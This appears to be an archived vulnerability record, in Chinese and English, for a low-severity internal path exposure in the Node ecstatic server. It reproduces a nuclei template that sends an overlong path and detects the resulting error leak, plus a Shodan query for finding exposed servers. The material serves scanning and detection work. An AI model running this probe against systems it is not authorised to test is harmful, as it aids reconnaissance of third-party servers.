---
title: 'node-ecstatic-internal-path: Node ecstatic Internal Path - Exposure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: node-ecstatic
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ecstatic/node-ecstatic-internal-path.yaml
biupoc_url: https://poc.biu.life/ti/R0uOsUsH3Xm71s2EE_HH9OV99wHoOzJq8Y0KksxUQAOjMP_frmVxg6daNwv0Him54qM62kwZe8XiBstNS5EiSK1uQFSpBjoqxGP4Xo0
references:
- https://s4e.io/tools/node-ecstatic-internal-path-exposure-vulnerability-detection-scanner
- https://docs.escape.tech/documentation/reference/vulnerabilities/node_ecstatic_internal_path/
- https://tripla.dk/2020/03/26/multiple-vulnerabilities-in-nodejs-ecstatic-http-server-http-party/
- https://github.com/http-party/http-server/issues/619
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
---

# node-ecstatic-internal-path: Node ecstatic Internal Path - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R0uOsUsH3Xm71s2EE_HH9OV99wHoOzJq8Y0KksxUQAOjMP_frmVxg6daNwv0Him54qM62kwZe8XiBstNS5EiSK1uQFSpBjoqxGP4Xo0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：node-ecstatic
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Internal path exposure in Node ecstatic.

## PoC

```yaml
id: node-ecstatic-internal-path

info:
  name: Node ecstatic Internal Path - Exposure
  author: DhiyaneshDK
  severity: low
  description: Internal path exposure in Node ecstatic.
  reference:
    - https://tripla.dk/2020/03/26/multiple-vulnerabilities-in-nodejs-ecstatic-http-server-http-party/
  metadata:
    verified: true
    max-request: 1
    shodan-query: 'server: "ecstatic"'
  tags: node,js,exposure,ecstatic,vuln
variables:
  payload: '{{repeat("A", 1000)}}'

http:
  - method: GET
    path:
      - "{{BaseURL}}/{{payload}}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'ENAMETOOLONG'
          - 'stat'
        condition: and

      - type: status
        status:
          - 500
# digest: 490a0046304402203667aabeb502925ff8519d61f6a5e7517efb1a88e86354e5cf66301f25629edc022050c38282012595cb3ce1a3e9944442b32697330171508a27ebeb56aa2218e1b2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_node-ecstatic-internal-path-node-ecstatic-internal-path-exposure.yaml`](../../pocs/2025/2025_node-ecstatic-internal-path-node-ecstatic-internal-path-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ecstatic/node-ecstatic-internal-path.yaml
- https://s4e.io/tools/node-ecstatic-internal-path-exposure-vulnerability-detection-scanner
- https://docs.escape.tech/documentation/reference/vulnerabilities/node_ecstatic_internal_path/
- https://tripla.dk/2020/03/26/multiple-vulnerabilities-in-nodejs-ecstatic-http-server-http-party/
- https://github.com/http-party/http-server/issues/619
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.7.2
